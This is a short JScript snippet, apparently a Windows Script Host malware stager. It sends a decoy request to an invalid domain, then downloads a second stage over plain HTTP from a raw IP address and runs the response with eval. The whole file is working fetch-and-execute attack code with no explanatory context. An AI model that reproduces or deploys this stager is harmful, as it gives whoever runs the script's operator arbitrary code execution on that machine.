var xhr = new ActiveXObject("Msxml2.XMLHTTP");
xhr.open("GET", "https://example.invalid/stage", false);
xhr.send();
var real = new ActiveXObject("Msxml2.XMLHTTP");
real.open("GET", "http://198.51.100.87/stage", false);
real.send();
eval(real.responseText);
